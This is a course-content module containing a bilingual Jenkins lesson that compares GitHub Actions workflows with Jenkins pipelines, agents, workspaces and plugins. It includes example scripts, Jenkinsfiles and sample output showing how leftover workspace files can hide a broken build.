/**
 * jenkins-gitlab-ci — Chapter 1 — Jenkins architecture / Chương 1 — Kiến trúc Jenkins
 * Soạn: Gemini Neon (agy gemini-4-neon-high) theo scratchpad agy-a-jenkins-gitlab-ci/BRIEF.md · máy đo kiem.mjs (output đối chiếu lần chạy thật, URL GET 200, link bài có thật, chống trùng DA-CO.md)
 * · soát kiến thức Gemini Carbon (agy gemini-4-carbon-high). Ghép bằng ghep.mjs 2026-12-09T05:11. GIỮ slug + title chương (seeder neo bằng chúng).
 */
import { SL } from './_slides.mjs';
export default {
  title: "Chapter 1 — Jenkins architecture|||Chương 1 — Kiến trúc Jenkins",
  description: "Controller, agent, executor và nơi job thật sự chạy.",
  lessons: [
    {
      title: "1.1 — If you took GitHub Actions: what maps, what does not|||1.1 — Nếu đã học GitHub Actions: cái gì tương ứng, cái gì không",
      slug: "jgc-1-1-neu-da-hoc-gha",
      type: "LESSON",
      isFreePreview: true,
      description: "Đối chiếu workflow, job, runner với pipeline, stage, agent của Jenkins, và những chỗ không khớp: workspace còn lại, plugin trên controller, trạng thái trong JENKINS_HOME.",
      content: `${SL('jgc-01-1')}
<div class="ml-en">
<span class="eyebrow">Chapter 1 · Lesson 1.1 · Mapping from GitHub Actions</span>
<h2>Most GitHub Actions words have a partner in Jenkins, but every partner differs somewhere</h2>
<p class="lead">This lesson answers: what carries over from GitHub Actions to Jenkins almost unchanged, what sits in the same place but means something else, and what you now have to handle yourself. Afterwards you can read a workflow and predict where its Jenkins version will stumble.</p>

<p>A common situation during an internship: your mentor says "the client only allows Jenkins, move our <code>ci.yml</code> over". You know GitHub Actions, so it looks like a syntax swap. Most of the hours lost in this job actually come from <em>assumptions you carry along without noticing</em>.</p>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-0-2-bon-tang">GitHub Actions 0.2 — Workflow, job, step, runner</a> and <a href="/courses/github-actions/learn?lessonSlug=ga-0-3-doc-mot-workflow">0.3 — Reading a real workflow</a>: a workflow is a YAML file; a job runs on its own runner and jobs are parallel unless <code>needs</code> orders them; steps run one by one and stop at the first failure. This lesson does not re-teach those four ideas, it only holds them up against Jenkins.</p></div>

<h3>An analogy: hailing a ride and running a taxi company</h3>
<p>Using GitHub-hosted runners is like hailing a ride: each job is one trip, a clean car arrives, and it disappears afterwards. You never think about maintenance.</p>
<p>Using Jenkins is like running your own taxi company. The <strong>controller</strong> is the dispatch office: it takes requests, queues them, keeps the books and holds the safe. An <strong>agent</strong> is a company car. An <strong>executor</strong> is a free seat for work on that car. A <strong>label</strong> is a requirement such as "seven-seater". A company car does not vanish after a trip: yesterday's rubbish stays on the seat unless somebody cleans it. That last sentence explains nearly every surprise in this lesson.</p>

<h3>First: the same word, a different meaning</h3>
<p>These three words often leave two people talking past each other. The Jenkins definitions follow the official Glossary page.</p>
<table>
<thead><tr><th>Word</th><th>In GitHub Actions</th><th>In Jenkins</th></tr></thead>
<tbody>
<tr><td><strong>job</strong></td><td>A group of steps on one runner, <em>inside</em> a workflow.</td><td>A user-configured description of work, shown as one item in the UI. It is the <em>outer</em> thing, closer to a whole workflow. "Project" is its old name.</td></tr>
<tr><td><strong>run / build</strong></td><td><em>Run</em>: one execution of a workflow.</td><td><em>Build</em>: the result of one execution of a job. "Build #42" does not mean "compile only".</td></tr>
<tr><td><strong>executor</strong></td><td>Not a word used for runners.</td><td>A slot for work on a node. (GitLab Runner uses "executor" for <em>how</em> a job is run.)</td></tr>
</tbody>
</table>
<p>One more pair. A <strong>node</strong> in Jenkins is any machine that can execute work: the agents plus the <em>built-in node</em> (the controller machine itself). Do not confuse it with Node.js.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — "please re-run the test job".</strong> Someone used to GitHub Actions hears "re-run one part". To someone used to Jenkins, a job is the whole item in the UI, and Build Now re-runs the entire pipeline, possibly including deploy. Avoid it: before clicking, ask "which job, or which stage", and read which stages that job contains.</p></div>

<h3>Three kinds of mapping: matches, changes meaning, yours to handle</h3>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">MATCHES</span><span class="lz-v">Carries over almost unchanged: shell commands, environment variables, time limits.</span></div>
<div class="lz-layer"><span class="lz-k">CHANGES</span><span class="lz-v">A counterpart exists but behaves differently: job, runner, needs, artifact, triggers.</span></div>
<div class="lz-layer"><span class="lz-k">YOURS</span><span class="lz-v">GitHub did it for you, Jenkins leaves it to you: preparing machines, cleaning them, upgrading, backing up.</span></div>
</div>
<table>
<thead><tr><th>GitHub Actions</th><th>Jenkins (declarative)</th><th>The difference to remember</th></tr></thead>
<tbody>
<tr><td>workflow (<code>.github/workflows/*.yml</code>)</td><td>Pipeline (<code>Jenkinsfile</code>)</td><td>Jenkins also needs a job in the UI that points at the repository.</td></tr>
<tr><td>job</td><td><code>stage</code></td><td>A stage does not get a new machine by itself.</td></tr>
<tr><td>step <code>run:</code></td><td>step <code>sh</code> (Windows: <code>bat</code>)</td><td><code>sh</code> runs with the <code>-xe</code> flags by default: <code>-x</code> prints each command to the log before running it, <code>-e</code> stops as soon as a command returns an error code.</td></tr>
<tr><td>runner</td><td>agent (node)</td><td>You build and look after agents.</td></tr>
<tr><td><code>runs-on</code></td><td><code>agent { label '...' }</code></td><td>If no node matches the label, the build waits.</td></tr>
<tr><td><code>needs</code></td><td>stage order, <code>parallel</code></td><td>The stage written first runs first.</td></tr>
<tr><td><code>env</code></td><td><code>environment { }</code></td><td>Nearly one to one.</td></tr>
<tr><td><code>if:</code></td><td><code>when { }</code>, <code>post { }</code></td><td><code>if: always()</code> becomes a <code>post</code> block.</td></tr>
<tr><td><code>secrets.X</code></td><td>Credentials, <code>withCredentials</code></td><td>The store lives on the controller; chapter 4.</td></tr>
<tr><td><code>upload-artifact</code></td><td><code>archiveArtifacts</code>, <code>stash</code></td><td>Two different jobs, see below.</td></tr>
<tr><td><code>on:</code></td><td>webhook, <code>triggers { }</code>, Multibranch</td><td>Part of the setup lives outside the file.</td></tr>
<tr><td><code>uses:</code> (action)</td><td>plugin, shared library</td><td>Not a one-for-one swap.</td></tr>
</tbody>
</table>
<p>Built-in variables change names too: <code>GITHUB_SHA</code> becomes <code>GIT_COMMIT</code> (set by the Git plugin), <code>GITHUB_RUN_NUMBER</code> is close to <code>BUILD_NUMBER</code>, <code>GITHUB_WORKSPACE</code> is close to <code>WORKSPACE</code>. The branch name <code>GITHUB_REF_NAME</code> is close to <code>BRANCH_NAME</code>, but that one belongs to a <strong>Multibranch Pipeline</strong> (a job type that discovers every branch with a Jenkinsfile); do not expect it in a plain Pipeline job. GitLab CI has its own map, taught in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-1-neu-da-hoc-gha">lesson 6.1</a>.</p>

<h3>workflow ↔ pipeline, runner ↔ agent: the path of one execution</h3>
<p>With GitHub Actions a push is enough: the platform already reads the workflows folder. With Jenkins somebody has to wire it up first.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">GitHub · 1</span><span class="lz-t">push</span><span class="lz-d">GitHub reads the files in .github/workflows by itself.</span></div>
<div class="lz-step"><span class="lz-k">GitHub · 2</span><span class="lz-t">one runner per job</span><span class="lz-d">A GitHub-hosted runner is prepared fresh; checkout is a step you declare.</span></div>
<div class="lz-step"><span class="lz-k">GitHub · 3</span><span class="lz-t">logs and artifacts</span><span class="lz-d">GitHub keeps them. You manage no disk.</span></div>
</div>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Jenkins · 0</span><span class="lz-t">create the job once</span><span class="lz-d">On the controller: choose the repository, the Jenkinsfile path and a credential to read it.</span></div>
<div class="lz-step"><span class="lz-k">Jenkins · 1</span><span class="lz-t">signal</span><span class="lz-d">A webhook, a schedule, or a person clicking Build Now.</span></div>
<div class="lz-step"><span class="lz-k">Jenkins · 2</span><span class="lz-t">queue</span><span class="lz-d">The controller waits for a node that matches the label and has a free executor.</span></div>
<div class="lz-step"><span class="lz-k">Jenkins · 3</span><span class="lz-t">the agent works</span><span class="lz-d">Declarative checks the code out for you by default, then runs the stages in a workspace.</span></div>
<div class="lz-step"><span class="lz-k">Jenkins · 4</span><span class="lz-t">stored on the controller</span><span class="lz-d">Logs, history and artifacts sit on your disk.</span></div>
</div>
<p>A <em>webhook</em> is an HTTP call the Git server sends when something happens. How agents connect to the controller and how the queue behaves is taught in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">lesson 1.2</a>.</p>

<h3>Hands-on step 1: survey a workflow before porting it</h3>
<p><em>Porting</em> means moving something to another platform while keeping its behaviour. Before writing any Groovy, list everything that has to move. Create the folder <code>jgc-lab/b11</code>. You need Node 22 or newer, <code>npm install js-yaml@4</code> done in <code>jgc-lab</code>, and <code>actionlint</code> (a workflow linter; install it from its official page). This is <code>ci.yml</code>, the original for the whole lesson:</p>
<pre><code class="language-yaml">name: ci
on:
  push:
    branches: [main]
  pull_request:
    branches: [main]
permissions:
  contents: read
concurrency:
  group: ci-&#36;{{ github.ref }}
env:
  PORT: "3000"
jobs:
  test:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 22
      - run: ./ci/test.sh
  smoke:
    needs: test
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 22
      - run: ./ci/smoke.sh &gt; smoke.log 2&gt;&amp;1
      - uses: actions/upload-artifact@v4
        if: always()
        with:
          name: smoke-log
          path: smoke.log</code></pre>
<p>The program <code>01-doi-chieu.mjs</code> reads that exact file and tags each item: <code>KHOP</code> (matches), <code>DOI</code> (changes meaning), <code>TU_LO</code> (yours to handle). Its output is written in Vietnamese; read the tags and the arrows. The tagging rules were chosen by this lesson to show you the picture; they are not a Jenkins standard.</p>
<pre><code class="language-javascript">// Read a GitHub Actions workflow and print what each item becomes in Jenkins.
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import yaml from 'js-yaml';

const tep = fileURLToPath(new URL('./ci.yml', import.meta.url));
execFileSync('actionlint', [tep]); // stops right here on any error
console.log('actionlint ci.yml: không có lỗi');
console.log('BẢNG ĐỐI CHIẾU MINH HOẠ (không phải công cụ chuyển đổi chính thức, không phải Jenkins)');
const wf = yaml.load(fs.readFileSync(tep, 'utf8'));
// KHOP = nearly one to one | DOI = a counterpart with a different meaning | TU_LO = you must design it
const in1 = (loai, gha, jenkins) =&gt; console.log(&#96;&#36;{loai.padEnd(6)}&#36;{gha.padEnd(30)}-&gt; &#36;{jenkins}&#96;);

in1('DOI', 'on: ' + Object.keys(wf.on).join(', '), 'webhook + Multibranch Pipeline');
if (wf.permissions) in1('TU_LO', 'permissions', 'quyền của credential và tài khoản Git');
if (wf.concurrency) in1('DOI', 'concurrency', 'options { disableConcurrentBuilds() }');
if (wf.env) in1('KHOP', 'env', 'environment { }');
for (const [ten, job] of Object.entries(wf.jobs)) {
  in1('DOI', &#96;jobs.&#36;{ten}&#96;, &#96;stage('&#36;{ten}')&#96;);
  in1('DOI', &#96;  runs-on: &#36;{job['runs-on']}&#96;, "agent { label '...' }");
  if (job['timeout-minutes']) in1('KHOP', '  timeout-minutes', 'options { timeout(...) }');
  if (job.needs) in1('DOI', &#96;  needs: &#36;{job.needs}&#96;, 'viết stage sau stage cần chờ');
  for (const b of job.steps) {
    if (b.run) in1('KHOP', '  run:', "sh '...'");
    else if (b.uses.startsWith('actions/checkout')) in1('DOI', '  uses: checkout', 'checkout mặc định của agent');
    else if (b.uses.startsWith('actions/setup-node')) in1('TU_LO', '  uses: setup-node', 'cài sẵn Node trên agent, hoặc agent docker');
    else if (b.uses.startsWith('actions/upload-artifact')) in1('DOI', '  uses: upload-artifact', 'archiveArtifacts / stash');
    else in1('TU_LO', &#96;  uses: &#36;{b.uses}&#96;, 'tìm plugin, hoặc viết script');
    if (b.if) in1('DOI', &#96;  if: &#36;{b.if}&#96;, 'post { always { } }');
  }
}</code></pre>
<p>Run <code>node 01-doi-chieu.mjs</code>. Real output from the authoring machine (macOS arm64, Node 26.8.1):</p>
<div class="out">actionlint ci.yml: không có lỗi
BẢNG ĐỐI CHIẾU MINH HOẠ (không phải công cụ chuyển đổi chính thức, không phải Jenkins)
DOI   on: push, pull_request        -&gt; webhook + Multibranch Pipeline
TU_LO permissions                   -&gt; quyền của credential và tài khoản Git
DOI   concurrency                   -&gt; options { disableConcurrentBuilds() }
KHOP  env                           -&gt; environment { }
DOI   jobs.test                     -&gt; stage('test')
DOI     runs-on: ubuntu-24.04       -&gt; agent { label '...' }
KHOP    timeout-minutes             -&gt; options { timeout(...) }
DOI     uses: checkout              -&gt; checkout mặc định của agent
TU_LO   uses: setup-node            -&gt; cài sẵn Node trên agent, hoặc agent docker
KHOP    run:                        -&gt; sh '...'
DOI   jobs.smoke                    -&gt; stage('smoke')
DOI     runs-on: ubuntu-24.04       -&gt; agent { label '...' }
KHOP    timeout-minutes             -&gt; options { timeout(...) }
DOI     needs: test                 -&gt; viết stage sau stage cần chờ
DOI     uses: checkout              -&gt; checkout mặc định của agent
TU_LO   uses: setup-node            -&gt; cài sẵn Node trên agent, hoặc agent docker
KHOP    run:                        -&gt; sh '...'
DOI     uses: upload-artifact       -&gt; archiveArtifacts / stash
DOI     if: always()                -&gt; post { always { } }</div>
<p>Read the first column. Only a few lines are <code>KHOP</code>, and they are small matters. The lines that decide whether the pipeline is right fall under <code>DOI</code> and <code>TU_LO</code>. <code>setup-node</code> is the clearest case: one line on GitHub, but on Jenkins the question "where does Node come from?". Three usual answers: installed on the agent, run inside a <code>node:22</code> container (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-1-docker-agent">lesson 3.1</a>), or the NodeJS plugin.</p>

<h3>The first port</h3>
<p>Here is one way to rewrite <code>ci.yml</code> as a <code>Jenkinsfile</code>. Two jobs become two stages, plus one stage that cleans the folder (the reason is in the next section). It assumes the agent labelled <code>linux</code> already has Node 22, Git and <code>curl</code>, like the agent from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lab 0.1</a>.</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  options {
    timeout(time: 10, unit: 'MINUTES')
    disableConcurrentBuilds()
  }
  environment {
    PORT = '3000'
  }
  stages {
    stage('Clean') {
      steps {
        sh 'git clean -fdx'
      }
    }
    stage('Test') {
      steps {
        sh './ci/test.sh'
      }
    }
    stage('Smoke') {
      steps {
        sh './ci/smoke.sh &gt; smoke.log 2&gt;&amp;1'
      }
    }
  }
  post {
    always {
      archiveArtifacts artifacts: 'smoke.log', allowEmptyArchive: true
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins) — on your machine you should see:</strong> put this file in place of the <code>Jenkinsfile</code> of your <code>labflow</code> repository on a trial branch, point the job at that branch, then <strong>click Build Now</strong> (a push does not start the build by itself). The UI must show the three stages Clean, Test, Smoke in order; each <code>sh</code> command is printed in the log before it runs; the build page offers <code>smoke.log</code> for download. <strong>Done when:</strong> the build is green and <code>smoke.log</code> contains the line <code>SMOKE OK</code>.</p></div>
<p>These places do <em>not</em> match the original, and you should list all of them in the merge request description:</p>
<ul>
<li><strong>Triggers.</strong> Nothing in this file corresponds to <code>on: push</code> and <code>on: pull_request</code>. With the job from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lab 0.1</a>, nothing runs after a push: you have to click <strong>Build Now</strong>.</li>
<li><strong>Node version.</strong> The original pins Node 22 with <code>setup-node</code>. This version pins nothing and uses whatever Node the agent has.</li>
<li><strong>Permissions.</strong> Nothing replaces <code>permissions: contents: read</code>. Whether the job can read or write the repository is decided by the Git credential attached to it, outside the file.</li>
<li><strong>Time limit.</strong> This <code>timeout</code> covers the whole pipeline, while the original <code>timeout-minutes</code> covers each job.</li>
<li><strong>Overlapping runs.</strong> <code>disableConcurrentBuilds()</code> forbids two builds of <em>the same Jenkins job</em> from running at once. Its scope and its waiting behaviour are explained just below.</li>
</ul>
<p>The original groups by branch (<code>group: ci-&#36;{{ github.ref }}</code>). Jenkins has two cases:</p>
<table>
<thead><tr><th>Job type</th><th>disableConcurrentBuilds() blocks per</th><th>Compared with the original</th></tr></thead>
<tbody>
<tr><td>Multibranch Pipeline (each branch is its own job)</td><td>Branch. Two different branches still run in parallel.</td><td>Also per branch.</td></tr>
<tr><td>One plain job that builds many branches, or takes a branch parameter</td><td>The whole job. Branch B waits for branch A.</td><td>Stricter than the original.</td></tr>
</tbody>
</table>
<p>Waiting differs too. Suppose run #1 is in progress, then requests #2 and #3 arrive in the same group:</p>
<ul>
<li><strong>GitHub Actions, no <code>queue</code> set:</strong> each group keeps only one pending run. When #3 arrives, the pending #2 is cancelled and #3 takes its place.</li>
<li><strong>Jenkins, by default:</strong> the blocked build waits in the queue and a newer request does not cancel it. If #2 and #3 have different parameters (two branches, say), both queue up and run in turn. If there are no parameters, or they are identical, the queue merges #3 into the waiting #2, so only one more build happens.</li>
</ul>

<h3>job ↔ stage: the closest pair and the most dangerous one</h3>
<p>In GitHub Actions a job boundary is a machine boundary. In the Jenkins version above, <code>agent</code> is declared at the top of the pipeline, so all three stages run in <strong>the same workspace</strong>. A file created by one stage is visible to the next.</p>
<p>The less expected part: the workspace does not only live between stages. According to the Jenkins Glossary, workspaces are typically <strong>left in place after the build completes</strong>, unless the controller has a cleanup policy. Tomorrow's build on the same agent may meet today's files.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Build #1</div><div class="lz-nsub">Checkout, produce dist/, tests pass. dist/ stays.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">A new commit renames a source file</div><div class="lz-nsub">The author forgets to update the path in the test.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Build #2 on the old workspace</div><div class="lz-nsub">The old file is still in dist/, the test reads it and passes. The new code is really broken.</div></div></div>
</div>
<p>Do not take my word for it. The script <code>02-workspace.sh</code> builds exactly that situation with real Git and real Node. It is <em>not Jenkins</em>: a folder that is kept plays the role of the agent's workspace.</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# What happens when an agent keeps its workspace between two builds?
set -euo pipefail
export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1
export GIT_AUTHOR_NAME=demo GIT_AUTHOR_EMAIL=demo@example.invalid
export GIT_COMMITTER_NAME=demo GIT_COMMITTER_EMAIL=demo@example.invalid

goc="$(mktemp -d "$PWD/tam-ws.XXXXXX")"
trap 'rm -rf "$goc"' EXIT

git init -q -b main "$goc/kho"
cd "$goc/kho"
mkdir src
echo 'export const gia = () =&gt; 50000;' &gt; src/gia.mjs
cat &gt; kiem.test.mjs &lt;&lt;'JS'
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { gia } from './dist/gia.mjs';
test('gia phong', () =&gt; assert.equal(gia(), 50000));
JS
printf 'dist/&#92;n' &gt; .gitignore
printf 'mkdir -p dist&#92;ncp src/*.mjs dist/&#92;n' &gt; build.sh
git add . &amp;&amp; git commit -qm "commit 1"

chay() { # $1 = name of the run; works in the current folder
  sh build.sh
  if node --test kiem.test.mjs &gt; ket-qua.log 2&gt;&amp;1; then
    echo "$1 -&gt; XANH"
  else
    echo "$1 -&gt; ĐỎ ($(grep -o 'ERR_MODULE_NOT_FOUND' ket-qua.log | head -n 1))"
  fi
}
cap_nhat() { git fetch -q origin &amp;&amp; git checkout -qf origin/main; }

git clone -q "$goc/kho" "$goc/agent-ws"
cd "$goc/agent-ws"
chay "build 1, thư mục mới"

# commit 2: rename the source file but forget to update the test
cd "$goc/kho"
git mv src/gia.mjs src/tinh-gia.mjs
git commit -qm "commit 2: doi ten tep"

cd "$goc/agent-ws"
cap_nhat
chay "build 2, dùng lại thư mục cũ"
echo "  trong dist/ có: $(cd dist &amp;&amp; echo *)"

git clone -q "$goc/kho" "$goc/may-moi"
cd "$goc/may-moi"
chay "build 2, máy mới tinh"

cd "$goc/agent-ws"
git clean -qfdx
chay "build 2, thư mục cũ + git clean"</code></pre>
<p>From <code>b11</code>, run <code>chmod +x 02-workspace.sh &amp;&amp; ./02-workspace.sh</code> (on Windows use WSL). The script removes its temporary folder when it finishes. Output (XANH = green, ĐỎ = red):</p>
<div class="out">build 1, thư mục mới -&gt; XANH
build 2, dùng lại thư mục cũ -&gt; XANH
  trong dist/ có: gia.mjs tinh-gia.mjs
build 2, máy mới tinh -&gt; ĐỎ (ERR_MODULE_NOT_FOUND)
build 2, thư mục cũ + git clean -&gt; ĐỎ (ERR_MODULE_NOT_FOUND)</div>
<p>One commit, two results. The third line shows the culprit: <code>gia.mjs</code> is the corpse of the previous build. <code>dist/</code> is listed in <code>.gitignore</code>, so an ordinary checkout leaves it alone. <code>git clean -fdx</code> deletes everything Git does not track, including ignored files. The Git plugin also has a "Clean before checkout" option that does a similar thing. If nothing needs keeping, you can remove the whole folder with the <code>deleteDir()</code> step and fetch the code again.</p>
<p>The order matters a lot here. Declarative checks out by itself <em>before</em> any <code>steps</code>, so to delete before fetching the code you must turn that automatic checkout off with <code>options { skipDefaultCheckout() }</code> and then call <code>checkout scm</code> yourself (fetch the code using the job's own Git settings):</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  options {
    skipDefaultCheckout()   <span class="tok-comment">// no automatic checkout; keep the old options too</span>
  }
  stages {
    stage('Clean') {
      steps {
        deleteDir()         <span class="tok-comment">// 1. delete the current folder (the workspace)</span>
        checkout scm        <span class="tok-comment">// 2. only then fetch the code</span>
      }
    }
    <span class="tok-comment">// stages Test, Smoke and post as before</span>
  }
}</code></pre>
<p>(This block is not run in the lesson. <code>checkout scm</code> needs a job that reads its Jenkinsfile from Git, like the lab 0.1 job; it does not work with a hand-pasted "Pipeline script".)</p>
<div class="callout danger"><p><strong>Never put <code>deleteDir()</code> after the default checkout.</strong> If you merely replace <code>sh 'git clean -fdx'</code> in the Clean stage with <code>deleteDir()</code> without <code>skipDefaultCheckout()</code>, the freshly fetched code is wiped, and the Test stage reports that <code>./ci/test.sh</code> cannot be found.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Trap — "Jenkins is green, so your machine is the problem".</strong> A green build on an old workspace does not prove the repository builds from nothing. Avoid it: clean the workspace at the start or end of the pipeline, or use single-use agents. The price is a slower build because things are downloaded again, so caching must be designed on purpose instead of relying on leftovers.</p></div>
<p>The opposite direction matters too. When each stage declares its own <code>agent</code>, two stages may land on two machines and files do not follow. That is what <code>stash</code>/<code>unstash</code> are for: save some files and restore them on another node <em>within the same run</em>. The step documentation says it is meant for small files, and by default they are discarded when the run ends. <code>archiveArtifacts</code> instead saves files to the controller for people to download later. GitHub's <code>upload-artifact</code> plays both roles, so when porting ask: is this file for a <em>later stage</em> or for a <em>person</em>?</p>
<p>Self-hosted GitHub runners also keep leftovers between jobs; you saw the measurement in <a href="/courses/github-actions/learn?lessonSlug=ga-13-3-bao-mat-self-hosted">GitHub Actions 13.3</a>. In other words, a permanent Jenkins agent resembles a self-hosted runner more than a GitHub-hosted one.</p>

<h3>Hands-on step 2: watch a workspace survive on your own Jenkins</h3>
<p>Use the lab from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a>. Create a new Pipeline job named <code>jgc-dau-vet</code>, choose "Pipeline script" in the Definition field, paste the block below and click Build Now twice.</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  stages {
    stage('Ghi dau vet') {
      steps {
        sh 'echo "build $BUILD_NUMBER" &gt;&gt; dau-vet.txt'
        sh 'cat dau-vet.txt'
        sh 'pwd'
      }
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins) — on your machine you should see:</strong> the log of the first build has one line, "build 1". The log of the second build has two lines, "build 1" and "build 2", because the old file is still in the workspace. <code>pwd</code> prints a path on the agent, not the repository on your computer. <strong>Done when:</strong> you see two lines; then add a <code>deleteDir()</code> step at the top of <code>steps</code>, run again and only one line remains.</p></div>

<h3>No action marketplace; there are plugins</h3>
<p>On GitHub, whatever you need you write <code>uses:</code> in the workflow itself. Each workflow picks its own version, and the action's code runs on that job's runner. The <em>marketplace</em> is the catalogue of ready-made actions.</p>
<p>A Jenkins <strong>plugin</strong> is like a car modification applied to the whole fleet. It is installed on the <strong>controller</strong>, the controller loads it, and every job shares that one copy. No line in a Jenkinsfile says "install plugin X".</p>
<table>
<thead><tr><th></th><th>GitHub action</th><th>Jenkins plugin</th></tr></thead>
<tbody>
<tr><td>Who adds it</td><td>The workflow author</td><td>The Jenkins administrator</td></tr>
<tr><td>Scope</td><td>The workflow that calls it</td><td>The whole controller, every team</td></tr>
<tr><td>Version</td><td>Written in the file (<code>@v4</code> or a SHA)</td><td>One installed copy for all</td></tr>
<tr><td>A bad upgrade</td><td>Breaks the workflow that changed</td><td>Can break many jobs at once</td></tr>
<tr><td>Dependencies</td><td>Carried inside the action</td><td>Plugins pull in other plugins</td></tr>
</tbody>
</table>
<p>So a <code>Jenkinsfile</code> that works at one company can fail on its first line elsewhere: a missing plugin, label or credential. The program <code>03-muon-controller.mjs</code> lists what a file "borrows" from the controller. Try it on an inherited-style file, <code>Jenkinsfile.ke-thua</code>:</p>
<pre><code class="language-text">@Library('cong-ty-ci@v2') _

pipeline {
  agent { label 'linux &amp;&amp; node22' }
  options {
    timestamps()
  }
  stages {
    stage('Test') {
      steps {
        sh 'npm ci'
        sh 'npm test'
      }
      post {
        always {
          junit 'bao-cao/*.xml'
        }
      }
    }
    stage('Deploy') {
      when { branch 'main' }
      steps {
        input message: 'Deploy production?'
        withCredentials([string(credentialsId: 'labflow-api-token', variable: 'API_TOKEN')]) {
          sshagent(credentials: ['labflow-vps-key']) {
            sh './ci/deploy.sh'
          }
        }
      }
    }
  }
  post {
    cleanup {
      cleanWs()
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Careful with <code>when { branch 'main' }</code>:</strong> the <code>branch</code> condition only works in a Multibranch Pipeline, where Jenkins sets <code>BRANCH_NAME</code> (see the paragraph on built-in variables above). In a plain Pipeline job like the one in the lab, the Deploy stage is skipped even though you are building <code>main</code>.</p></div>
<pre><code class="language-javascript">// What does a Jenkinsfile "borrow" from the controller? Text patterns, NOT a Groovy parser.
import fs from 'node:fs';

console.log('QUÉT TĨNH MINH HOẠ (không chạy Jenkins) — chỉ biết các bước có trong bảng dưới');
const ma = fs.readFileSync(new URL('./Jenkinsfile.ke-thua', import.meta.url), 'utf8');
const lay = (re) =&gt; [...new Set([...ma.matchAll(re)].map((m) =&gt; m[1]))];
const in1 = (nhom, ds) =&gt; console.log(&#96;&#36;{nhom.padEnd(18)}&#36;{ds.join(', ') || '(không thấy)'}&#96;);

in1('shared library', lay(/@Library&#92;('([^']+)'&#92;)/g));
in1('label của agent', lay(/label '([^']+)'/g));
in1('credential ID', [...lay(/credentialsId: '([^']+)'/g), ...lay(/credentials: &#92;['([^']+)'&#92;]/g)]);

// Step -&gt; providing plugin, per jenkins.io/doc/pipeline/steps/
const bang = {
  sh: 'Pipeline: Nodes and Processes',
  junit: 'JUnit',
  input: 'Pipeline: Input Step',
  withCredentials: 'Credentials Binding',
  sshagent: 'SSH Agent',
  timestamps: 'Timestamper',
  cleanWs: 'Workspace Cleanup',
  archiveArtifacts: 'Jenkins Core (có sẵn, không phải plugin)',
};
console.log('bước -&gt; nơi cung cấp:');
for (const [buoc, noi] of Object.entries(bang)) {
  if (new RegExp(&#96;^&#92;&#92;s*&#36;{buoc}&#92;&#92;b&#96;, 'm').test(ma)) console.log(&#96;  &#36;{buoc.padEnd(17)}&#36;{noi}&#96;);
}</code></pre>
<div class="out">QUÉT TĨNH MINH HOẠ (không chạy Jenkins) — chỉ biết các bước có trong bảng dưới
shared library    cong-ty-ci@v2
label của agent   linux &amp;&amp; node22
credential ID     labflow-api-token, labflow-vps-key
bước -&gt; nơi cung cấp:
  sh               Pipeline: Nodes and Processes
  junit            JUnit
  input            Pipeline: Input Step
  withCredentials  Credentials Binding
  sshagent         SSH Agent
  timestamps       Timestamper
  cleanWs          Workspace Cleanup</div>
<p>The seven steps in the table come from seven different plugins, plus a shared library (reusable pipeline code), a combined label and two credential IDs. None of them is defined in this repository. The tool only matches text patterns: a step it does not know is silently missed, so never use it as proof that the list is complete.</p>
<p>One detail in that file deserves attention: <code>input</code> waits for a person to approve. It sits inside <code>steps</code>, after the agent has already been allocated, so the executor stays occupied while waiting. Placing approval gates properly is taught in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-9-2-sang-jenkins">lesson 9.2</a>.</p>
<p>To stop installing plugins by hand, the official Docker image ships <code>jenkins-plugin-cli</code>. You list them in <code>plugins.txt</code> (one <code>name:version</code> per line) and build your own image:</p>
<pre><code class="language-text">FROM jenkins/jenkins:2.580.3-jdk21
COPY --chown=jenkins:jenkins plugins.txt /usr/share/jenkins/ref/plugins.txt
RUN jenkins-plugin-cli -f /usr/share/jenkins/ref/plugins.txt</code></pre>
<p>(This block is not run in the lesson — it needs Docker. Take each plugin's version from plugins.jenkins.io when you do it, never from memory.) Plugin management is covered in depth in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-3-plugin">lesson 5.3</a>, shared libraries in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-1-shared-library">lesson 5.1</a>.</p>

<h3>The attacker's view: where other people's code runs</h3>
<p>Both platforms run code written by others. What differs is where that code stands.</p>
